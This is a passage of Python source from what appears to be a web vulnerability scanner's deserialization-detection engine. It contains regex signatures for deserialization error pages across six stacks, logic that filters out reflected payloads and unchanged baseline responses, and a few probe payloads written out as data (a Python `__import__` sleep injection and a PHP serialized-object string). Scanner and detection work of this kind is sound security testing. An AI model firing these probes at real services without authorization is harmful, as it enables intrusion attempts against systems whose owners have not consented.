            try:
                delay_payloads = {  # noqa: F841 - 赋值用于触发副作用或保留调试线索
                    "python": "__import__('time').sleep(3)//",
                    "php": "O:8:\"test\":0:{}",       # 轻量对象实例化探测（真实延时用严谨方式避免）
                    "node": "{}",
                    "ruby": "{}",
                }
                # 简化：以时间差判定（无注入 payload，仅观察错误回显已命中后的稳定签名）
                # 这里不真正 sleep（避免误判），返回空串表示"错误回显已足够"
                return ""
            except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                return ""
        return ""

    # 2026-10-21（capgap）：基线错误回显规则。
    # 场景：接口对任意输入都直接吐反序列化异常页（错误页静态，注入前后响应一致），
    # 主动注入对比法拿不到任何差分，只能对**基线响应本身**判定。
    # 每条规则 = (技术栈标签, 必须同时命中的签名组, 描述) —— 组内 AND，避免把普通
    # 页面里零散关键词当实锤；fail-closed：宁可漏报不误报。
    BASELINE_ERROR_RULES = [
        ('python', [r'UnpicklingError|pickle\.(?:Un)?PicklingError|_pickle|cPickle'
                     r'|unsupported pickle protocol|bad marshal data',
                     r'Exception|Error|Traceback|not implemented for this type'],
         'pickle/cPickle 反序列化异常回显'),
        ('dotnet', [r'System\.Runtime\.Serialization|SerializationException|BinaryFormatter'
                     r'|LosFormatter|ObjectDataProvider|ObjectStateFormatter|DataContractSerializer',
                     r'Exception|TypeLoadException|MissingMethodException|could not load type|error'],
         '.NET 序列化(BinaryFormatter 等)异常回显'),
        ('java', [r'java\.io\.(?:ObjectInputStream|NotSerializableException|InvalidClassException'
                  r'|StreamCorruptedException|OptionalDataException)|NotSerializableException'
                  r'|InvalidClassException|ObjectStreamException',
                  r'Exception|Error'],
         'Java 反序列化异常回显'),
        ('php', [r'unserialize\s*\(|__PHP_Incomplete_Class|O:\d+:"',
                 r'Error|Notice|Fatal|Warning'],
         'PHP 对象注入(unserialize)异常回显'),
        ('ruby', [r'Marshal\.load|Marshal\.dump', r'Error|Exception|TypeError'],
         'Ruby Marshal 反序列化异常回显'),
        ('node', [r'node-serialize|_\$\$ND_FUNC|SerializationError', r'Error|Exception'],
         'Node 反序列化异常回显'),
    ]

    def _match_baseline_error_echo(self, resp_text: str):
        """基线响应本身是否就是反序列化错误页；返回 (技术栈, 描述) 或 None。"""
        text = str(resp_text or '')
        if not text:
            return None
        for tech, sigs, desc in self.BASELINE_ERROR_RULES:
            if all(re.search(sig, text, flags=re.IGNORECASE) for sig in sigs):
                return tech, desc
        return None

    def _sigs_for_tech(self, tech: str) -> List[str]:
        """取某技术栈的错误签名表（空表表示该栈无判据）。"""
        return {
            'java': self.JAVA_ERROR_SIGS,
            'php': self.PHP_ERROR_SIGS,
            'python': self.PY_ERROR_SIGS,
            'ruby': self.RUBY_ERROR_SIGS,
            'node': self.NODE_ERROR_SIGS,
            # 2026-10-30（8791 R5）：与 dotnet_deserialization.DOTNET_ERROR_SIGS 对齐——
            # /api/dotnet 靶点 500 响应 'System.Runtime.Serialization: TypeLoadException'
            # 此前在本引擎无任何组可命中 ⇒ payload 打了也判 None。
            'dotnet': self.DOTNET_ERROR_SIGS,
        }.get(tech, [])

    def _match_error_sig(
        self,
        resp_text: str,
        tech: str,
        payload: str = "",
        baseline_text: str = "",
    ) -> bool:
        """响应文本是否构成**反序列化错误证据**。

        2026-11-08（判据恒真事故）后有三层把关，缺一不可：

        1) **签名专有化**：签名表只保留反序列化专有特征（序列化框架异常类名 /
           原生序列化异常族 / 反序列化栈帧），通用词（'Unexpected token' /
           'SyntaxError' / 'cannot be cast to' …）已移除 ⇒ 任意 400 JSON 错误页
           不再命中。

        2) **反射排除**：若本次注入的 payload 文本（原文 / percent-encoded /
           quote_plus 形态）出现在响应里，说明这段报错**可能只是把 payload
           回显出来** ⇒ 只能算回显，不能算反序列化证据。判据复用
           vulnclaw.engines.base 的 is_likely_reflection / _payload_variants
           （**不在本文件另造第二套反射判据表**）。

        3) **基线差分**：若**未注入**时的基线响应文本里已经出现同一条错误签名，
           说明该接口本来就返回这个错误页 ⇒ 注入没造成任何差分 ⇒ 不算注入证据。

        与 dotnet_deserialization._match_error_sig 的 K3 守卫同源（响应里
        签名出现次数必须多于 payload 里出现的次数）。
        """
        sigs = self._sigs_for_tech(tech)
        if not sigs:
            return False
        text = str(resp_text or "")
        if not text:
            return False

        # ---- 2) 反射排除：payload 回显 ⇒ 只算回显 ----
        if payload and is_likely_reflection(text, payload):
            # 响应里出现了本次注入的 payload（原文 / percent-encoded / quote_plus
            # 三种形态，由 base.is_likely_reflection 统一识别）⇒ 这段报错至多是
            # "目标把我的 payload 原样吐回来了"，**不是**服务端解析后的反序列化证据。
            #
            # 真 gadget 形态不受影响：真实异常栈只带类型名片段
            # （java.io.NotSerializableException / com.fasterxml.jackson.…），
            # 不会把整段 payload 原样搬进报错文本 ⇒ is_likely_reflection 为 False。
            #
            # 与 dotnet_deserialization 的 K3 守卫同源（那边用"响应里签名出现次数
            # 必须多于 payload 里出现次数"表达同一件事）；这里直接按不变量取严：
            # 出现回显 ⇒ 一律只算回显。
            return False

        # ---- 3) 基线差分：基线已有同一签名 ⇒ 注入无差分 ----
        if baseline_text and self._baseline_has_same_sig(text, baseline_text, sigs):
            return False

        for sig in sigs:
            if re.search(sig, text, flags=re.IGNORECASE):
                return True
        return False

    def _baseline_has_same_sig(self, text: str, baseline_text: str, sigs: List[str]) -> bool:
        """基线（未注入）响应里是否已出现**同一条**错误签名。

        命中 ⇒ 说明这是接口本来就有的静态错误页，注入前后响应一致 ⇒ 无差分，
        不能算"注入导致"的反序列化证据。
        """
        base_l = str(baseline_text or "").lower()
        if not base_l:
            return False
        for sig in sigs:
            if not re.search(sig, text, flags=re.IGNORECASE):
                continue
            if re.search(sig, base_l, flags=re.IGNORECASE):
                return True
        return False


def parse_qs_lite(qs: str) -> Dict[str, List[str]]:
    from urllib.parse import parse_qs
    if not qs:
        return {}
    return parse_qs(qs, keep_blank_values=True)


__all__ = ['DeserializationEngine']